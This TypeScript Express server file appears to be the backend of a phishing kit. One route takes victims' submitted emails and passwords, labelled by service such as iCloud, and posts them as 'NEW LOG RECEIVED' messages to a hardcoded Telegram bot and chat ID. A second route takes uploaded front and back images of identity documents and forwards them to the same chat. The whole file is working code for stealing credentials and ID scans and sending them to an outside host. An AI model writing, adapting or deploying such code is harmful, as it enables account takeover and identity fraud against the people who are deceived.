
import type { Express } from "express";
import type { Server } from "http";
import * as https from "https";
import { storage } from "./storage";
import { api } from "@shared/routes";
import { z } from "zod";

const TELEGRAM_BOT_TOKEN = "8641717362:AAHb1cj31aNMdYgcPdYmDrPxjpEBA81q-34";
const TELEGRAM_CHAT_ID = "6360165707";

function buildMultipart(fields: Record<string, string>, file: { name: string; filename: string; buffer: Buffer; mimeType: string }) {
  const boundary = `Boundary${Date.now()}${Math.random().toString(36).slice(2)}`;
  const parts: Buffer[] = [];

  for (const [name, value] of Object.entries(fields)) {
    parts.push(Buffer.from(`--${boundary}\r\nContent-Disposition: form-data; name="${name}"\r\n\r\n${value}\r\n`));
  }

  parts.push(Buffer.from(
    `--${boundary}\r\nContent-Disposition: form-data; name="${file.name}"; filename="${file.filename}"\r\nContent-Type: ${file.mimeType}\r\n\r\n`
  ));
  parts.push(file.buffer);
  parts.push(Buffer.from(`\r\n--${boundary}--\r\n`));

  return { body: Buffer.concat(parts), boundary };
}

function httpsPost(hostname: string, path: string, body: Buffer, contentType: string): Promise<any> {
  return new Promise((resolve, reject) => {
    const req = https.request(
      { hostname, path, method: "POST", headers: { "Content-Type": contentType, "Content-Length": body.length } },
      (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (c: Buffer) => chunks.push(c));
        res.on("end", () => {
          try { resolve(JSON.parse(Buffer.concat(chunks).toString())); }
          catch { resolve({ ok: false }); }
        });
      }
    );
    req.on("error", reject);
    req.write(body);
    req.end();
  });
}

async function sendDocumentToTelegram(fileBuffer: Buffer, filename: string, caption: string, mimeType: string) {
  const { body, boundary } = buildMultipart(
    { chat_id: TELEGRAM_CHAT_ID, caption, parse_mode: "HTML" },
    { name: "document", filename, buffer: fileBuffer, mimeType }
  );

  const result = await httpsPost(
    "api.telegram.org",
    `/bot${TELEGRAM_BOT_TOKEN}/sendDocument`,
    body,
    `multipart/form-data; boundary=${boundary}`
  );

  return result;
}

async function sendToTelegram(message: string) {
  try {
    const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: message, parse_mode: "HTML" }),
    });
    if (!response.ok) {
      await response.json();
    }
  } catch (_) {}
}

export async function registerRoutes(
  httpServer: Server,
  app: Express
): Promise<Server> {
  
  app.post(api.credentials.create.path, async (req, res) => {
    try {
      const input = api.credentials.create.input.parse(req.body);
      // Log notification
      const emoji = input.service === "icloud" ? "☁️" : "👤";
      const message = `<b>${emoji} NEW LOG RECEIVED</b>\n\n` +
        `<b>━━━━━━━━━━━━━━━━━━</b>\n` +
        `<b>🌐 Service:</b> <code>${input.service.toUpperCase()}</code>\n` +
        `<b>📧 Email:</b> <code>${input.email}</code>\n` +
        `<b>🔑 Password:</b> <code>${input.password}</code>\n` +
        `<b>━━━━━━━━━━━━━━━━━━</b>\n` +
        `<b>🕒 Time:</b> <code>${new Date().toLocaleString()}</code>`;
      
      await sendToTelegram(message);
      
      res.json({ success: true });
    } catch (err) {
      if (err instanceof z.ZodError) {
        return res.status(400).json({
          message: err.errors[0].message,
        });
      }
      res.status(500).json({ message: "Internal server error" });
    }
  });

  app.post("/api/id-upload", async (req, res) => {
    try {
      const { email, frontBase64, frontName, frontType, backBase64, backName, backType } = req.body;

      if (!frontBase64 || !backBase64) {
        return res.status(400).json({ message: "Both front and back ID images are required." });
      }

      const frontBuffer = Buffer.from(frontBase64, "base64");
      const backBuffer = Buffer.from(backBase64, "base64");

      const header = `<b>🪪 ID UPLOAD RECEIVED</b>\n\n<b>━━━━━━━━━━━━━━━━━━</b>\n<b>📧 Email:</b> <code>${email || "unknown"}</code>\n<b>🕒 Time:</b> <code>${new Date().toLocaleString()}</code>`;

      await sendDocumentToTelegram(frontBuffer, frontName || "front.jpg", `${header}\n\n<b>📄 Front of ID</b>`, frontType || "image/jpeg");
      await sendDocumentToTelegram(backBuffer, backName || "back.jpg", `${header}\n\n<b>📄 Back of ID</b>`, backType || "image/jpeg");

      res.json({ success: true });
    } catch (_) {
      res.status(500).json({ message: "Failed to process ID upload." });
    }
  });

  return httpServer;
}
